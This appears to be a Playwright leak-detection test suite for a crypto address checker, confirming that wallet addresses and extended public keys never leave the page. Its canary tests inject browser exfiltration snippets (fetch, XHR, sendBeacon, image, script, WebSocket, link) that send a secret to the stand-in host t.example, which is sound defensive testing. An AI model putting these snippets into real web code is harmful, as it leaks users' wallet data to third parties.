// Fails if an xpub, ypub or zpub, or an address derived from one, leaves the page in any network request,
// or lands in location.search, a non-fragment URL, a cross-origin link or the Referer.
// Typed addresses may go to a chain explorer (that is how the checker works) and nowhere else.
// Real browser, request interception on the whole context, local static server, no real network.
//   Needs Playwright with Chromium, same as tests/e2e/p2pk.e2e.mjs: npm i --no-save playwright@1.49.1 && npx playwright install chromium
//   Run with: npm run test:leak
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
const { chromium } = createRequire(import.meta.url)('playwright');
import { startSite, mockOutsideWorld, attachMonitor, describe } from './leak-lib.mjs';
import { BIP84, BIP86, secretsOf } from '../fixtures/xpub-vectors.mjs';
import { BTC_P2WPKH, BTC_P2SH, ETH_EOA, SOL_WALLET } from '../_mock.mjs';

// ---- Hook for the xpub wallet scan (#41). ----
// Skip rule: an xpub case skips only when neither the xpub input (XPUB.input) nor any other part of the
// xpub UI (the rest of XPUB) is on the page. If the input is there, the case runs and any failure fails
// CI. If some other part of the xpub UI is there but the input is missing, the case fails too, so a
// renamed or removed input cannot turn the check into a silent skip.
export const XPUB = {
  input: '#xpub',        // text input / textarea the extended public key is pasted into
  go: '#xpubGo',         // button that runs the derivation (Enter in the input is used if it is missing)
  warn: '#xpubWarn',     // role=alert, shown for rejected input (xprv, bad checksum)
  msg: '#xpubMsg',       // status line
  out: 'ol#xpubOut',     // list of previewed addresses
  type: '#xpubType',     // Address type select, used only if it is on the page
};
// Hosts a TYPED address may be sent to. Derived addresses get no such allowance: see the xpub tests.
const LOOKUP_HOSTS = ['mempool.space', 'blockstream.info', 'ethereum-rpc.publicnode.com', 'eth.llamarpc.com', 'cloudflare-eth.com', 'eth.blockscout.com', 'solana-rpc.publicnode.com', 'api.mainnet-beta.solana.com'];
// Explorer pages the result card links to. Click-through only, so links may carry the typed address, requests may not.
const LINK_HOSTS = ['etherscan.io', 'solscan.io'];
const RELAY_PATHS = ['/api/btc', '/api/rpc'];
const BTC_P2PKH = '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa';
const BTC_P2TR = 'bc1p5cyxnuxmeuwuvkwfem96lqzszd02n6xdcjrs20cac6yqjjwudpxqkedrcr';

let site, browser;
before(async () => { site = await startSite(); browser = await chromium.launch(); });
after(async () => { await browser?.close(); await site?.close(); });

async function session(policy) {
  const context = await browser.newContext();
  await mockOutsideWorld(context, site.origin);
  const monitor = await attachMonitor(context, { siteOrigin: site.origin, lookupHosts: LOOKUP_HOSTS, relayPaths: RELAY_PATHS, linkHosts: LINK_HOSTS, ...policy });
  const page = await context.newPage();
  return { context, page, monitor };
}
const settle = async page => { await page.waitForLoadState('networkidle').catch(() => {}); await page.waitForTimeout(1500); };
const label = s => s.slice(0, 10) + '...';
const asSecrets = list => list.map(value => ({ value, label: label(value) }));
async function expectClean(s, why) {
  await s.monitor.checkPage(s.page, site.origin);
  const report = await s.monitor.report();
  assert.deepEqual(report, [], `${why}\n  ${report.join('\n  ')}`);
}

/* ---------- address input: the checker's current behaviour ---------- */

const ADDRESSES = [['BTC P2WPKH', BTC_P2WPKH], ['BTC P2SH', BTC_P2SH], ['BTC P2PKH', BTC_P2PKH], ['BTC P2TR', BTC_P2TR], ['ETH', ETH_EOA], ['SOL', SOL_WALLET]];
const FLOWS = {
  'main form': async (page, a) => {
    await page.fill('#addr', a); await page.click('#go');
    await page.waitForFunction(() => { const o = document.querySelector('#out'); return o && !o.querySelector('.empty'); });
  },
  'hero form': async (page, a) => {
    await page.fill('#haddr', a); await page.press('#haddr', 'Enter');
    await page.waitForFunction(() => { const o = document.querySelector('#out'); return o && !o.querySelector('.empty'); });
  },
  'portfolio scan': async (page, a) => {
    // the trailing space turns the address into a chip first, so the layout does not shift under the click
    await page.fill('#multi', a + ' '); await page.waitForSelector('#chips .chip'); await page.click('#scan');
    await page.waitForFunction(() => /^Done/.test(document.querySelector('#scanMsg').textContent));
  },
};
for (const [flow, run] of Object.entries(FLOWS)) {
  for (const [name, addr] of ADDRESSES) {
    test(`address input (${flow}, ${name}): only a chain explorer sees it`, { timeout: 60000 }, async () => {
      const s = await session({ mode: 'lookup', secrets: asSecrets([addr]) });
      try {
        await s.page.goto(site.origin + '/');
        await run(s.page, addr);
        await settle(s.page);
        await expectClean(s, `address ${name} leaked`);
        // not vacuous: the address really was looked up, which is the one place it may go
        const looked = s.monitor.requests.filter(r => r.url.includes(addr) || (r.method === 'POST' && LOOKUP_HOSTS.some(h => r.url.includes(h))));
        assert.ok(looked.length > 0, 'no lookup request seen, the flow did not run');
      } finally { await s.context.close(); }
    });
  }
}

/* ---------- xpub input: the xpub wallet scan (#41) ---------- */

// Applies the skip rule above. Returns true when the case must run; skips the test only when no part of
// the xpub UI is on the page; fails when part of it is there but the input is not.
async function xpubCaseRuns(page, t) {
  if (await page.locator(XPUB.input).count()) return true;
  const others = [];
  for (const [name, sel] of Object.entries(XPUB)) {
    if (name !== 'input' && await page.locator(sel).count()) others.push(sel);
  }
  assert.deepEqual(others, [], XPUB.input + ' is missing, but other parts of the xpub UI are on the page (' + others.join(', ') + '). Update XPUB at the top of this file so the xpub cases run.');
  t.skip('xpub input is not on this page yet (no ' + XPUB.input + ' and no other xpub UI). The xpub cases run once the xpub wallet scan (#41) is in.');
  return false;
}

// type: value for the Address type select (#xpubType), undefined leaves it on Auto.
// shows: the script formats the preview must list, as keys of the fixture rows. A plain xpub on Auto
// previews all three single-signature formats, so the test proves each of them was derived and checked.
const XPUB_CASES = [
  ['BIP-84 zpub', BIP84, BIP84.zpub, undefined, ['p2wpkh']],
  ['BIP-84 ypub (same key)', BIP84, BIP84.ypub, undefined, ['p2sh']],
  ['BIP-84 xpub (same key)', BIP84, BIP84.xpub, undefined, ['p2pkh', 'p2sh', 'p2wpkh']],
  ['BIP-84 xpub, Address type set to all three', BIP84, BIP84.xpub, 'all', ['p2pkh', 'p2sh', 'p2wpkh']],
  ['BIP-84 zpub, Address type set to legacy', BIP84, BIP84.zpub, 'p2pkh', ['p2pkh']],
  ['BIP-86 xpub', BIP86, BIP86.xpub, undefined, ['p2pkh', 'p2sh', 'p2wpkh']],
  // P2TR (BIP-86) case: the bc1p derived addresses are watched (secretsOf includes every p2tr value), but
  // they are not required to appear, because the current xpub wallet scan (#41) does not preview P2TR.
  // Once it does, any bc1p address it shows is checked like the others. No script format is required
  // to be listed for this case, so it passes whether the preview shows P2TR or not. Address type is set to Taproot
  // only if the select offers that option.
  ['BIP-86 xpub, P2TR derived addresses watched', BIP86, BIP86.xpub, 'p2tr', []],
];
for (const [name, fixture, key, type, shows] of XPUB_CASES) {
  test(`xpub input (${name}): neither the key nor any derived address leaves the page`, { timeout: 90000 }, async t => {
    const s = await session({ mode: 'strict', secrets: asSecrets(secretsOf(fixture)) });
    try {
      await s.page.goto(site.origin + '/');
      if (!(await xpubCaseRuns(s.page, t))) return;
      await s.page.fill(XPUB.input, key);
      if (type !== undefined && await s.page.locator(XPUB.type).count()
        && await s.page.locator(XPUB.type + ' option[value="' + type + '"]').count()) await s.page.selectOption(XPUB.type, type);
      if (await s.page.locator(XPUB.go).count()) await s.page.click(XPUB.go); else await s.page.press(XPUB.input, 'Enter');
      await settle(s.page);
      // not vacuous: the key was accepted and addresses were previewed, so derivation really ran
      assert.equal(await s.page.locator(XPUB.warn).isVisible().catch(() => false), false, 'the fixture key was rejected');
      const shown = await s.page.locator(`${XPUB.out} > li`).allTextContents();
      assert.ok(shown.length > 0, `${XPUB.out} is empty, nothing was derived`);
      // every format the preview is expected to list really appears, with the fixture addresses
      for (const fmt of shows) {
        const want = [...fixture.receive, ...fixture.change].map(r => r[fmt]).filter(Boolean);
        assert.ok(want.length && want.some(a => shown.some(text => text.includes(a))), `${XPUB.out} lists no ${fmt} address from the fixture`);
      }
      // the watched list must include the P2TR (bc1p) derived addresses whenever the fixture has them
      const p2tr = [...fixture.receive, ...fixture.change].map(r => r.p2tr).filter(Boolean);
      assert.ok(p2tr.every(a => secretsOf(fixture).includes(a)), 'a P2TR derived address is missing from the watched list');
      await expectClean(s, `${name}: key or derived address leaked`);
    } finally { await s.context.close(); }
  });
}

test('xpub input: a private key is rejected without any request carrying it', { timeout: 60000 }, async t => {
  // BIP-32 test vector 1 master xprv. Public test data, not a wallet.
  const xprv = 'xprv9s21ZrQH143K3QTDL4LXw2F7HEK3wJUD2nW2nRk4stbPy6cq3jPPqjiChkVvvNKmPGJxWUtg6LnF5kejMRNNU3TGtRBeJgk33yuGBxrMPHi';
  const s = await session({ mode: 'strict', secrets: asSecrets([xprv]) });
  try {
    await s.page.goto(site.origin + '/');
    if (!(await xpubCaseRuns(s.page, t))) return;
    await s.page.fill(XPUB.input, xprv);
    if (await s.page.locator(XPUB.go).count()) await s.page.click(XPUB.go); else await s.page.press(XPUB.input, 'Enter');
    await settle(s.page);
    assert.equal(await s.page.locator(XPUB.warn).isVisible().catch(() => false), true, 'xprv was not rejected with an alert');
    await expectClean(s, 'xprv leaked');
  } finally { await s.context.close(); }
});

/* ---------- the monitor itself: it must see every channel, or a green run means nothing ---------- */

const CANARIES = {
  'fetch, secret in path': [`fetch('https://t.example/p/' + S)`, 'url-path'],
  'fetch, secret in query': [`fetch('https://t.example/c?k=' + S)`, 'url-query'],
  'fetch, secret in body': [`fetch('https://t.example/c', { method: 'POST', body: JSON.stringify({ k: S }) })`, 'body'],
  'fetch, secret in header': [`fetch('https://t.example/c', { headers: { 'x-trace': S } })`, 'header:x-trace'],
  'XHR': [`(() => { const x = new XMLHttpRequest(); x.open('POST', 'https://t.example/x'); x.send(S); })()`, 'body'],
  'sendBeacon': [`navigator.sendBeacon('https://t.example/b', S)`, 'body'],
  'image request': [`(new Image()).src = 'https://t.example/i.gif?k=' + S`, 'url-query'],
  'script tag': [`document.head.append(Object.assign(document.createElement('script'), { src: 'https://t.example/s.js?k=' + S }))`, 'url-query'],
  'WebSocket': [`new WebSocket('wss://t.example/ws').addEventListener('open', e => e.target.send(S))`, 'body'],
  'same-origin request': [`fetch('/collect?k=' + S)`, 'url-query'],
  'Referer of a follow-up request': [`history.replaceState(null, '', '/?x=' + S); fetch('/ping')`, 'referer'],
  'location.search': [`history.replaceState(null, '', '/?k=' + S)`, 'page-search'],
  'cross-origin link in the DOM': [`document.body.append(Object.assign(document.createElement('a'), { href: 'https://x.com/i?u=' + S }))`, 'link-other-origin'],
};
for (const [name, [code, where]] of Object.entries(CANARIES)) {
  test(`monitor canary: ${name} is caught`, { timeout: 30000 }, async () => {
    const secret = BIP84.zpub;
    const s = await session({ mode: 'strict', secrets: asSecrets([secret]) });
    try {
      await s.page.goto(site.origin + '/xposure');
      await s.page.evaluate(`(S => { ${code} })(${JSON.stringify(secret)})`);
      await s.page.waitForTimeout(800);
      await s.monitor.checkPage(s.page, site.origin);
      await s.monitor.done();
      assert.ok(s.monitor.findings.some(h => h.where === where), `expected a ${where} finding, got: ${s.monitor.findings.map(describe).join(' | ') || 'nothing'}`);
    } finally { await s.context.close(); }
  });
}

test('monitor canary: a secret in the page fragment is fine for the page but is caught when analytics reports the URL', { timeout: 30000 }, async () => {
  // The real Vercel script POSTs location.href, fragment included, to /_vercel/insights/view.
  // A share link that keeps an address in the fragment must strip it with va('beforeSend').
  const secret = BIP84.receive[0].p2wpkh;
  const s = await session({ mode: 'strict', secrets: asSecrets([secret]) });
  try {
    await s.page.goto(`${site.origin}/xposure#${secret}`);
    await settle(s.page);
    await s.monitor.checkPage(s.page, site.origin);
    await s.monitor.done();
    assert.deepEqual(s.monitor.findings.filter(h => h.kind === 'page-url'), []);
    assert.ok(s.monitor.findings.some(h => h.kind === 'request' && h.path === '/_vercel/insights/view' && h.where === 'body'), 'analytics body was not flagged');
  } finally { await s.context.close(); }
});
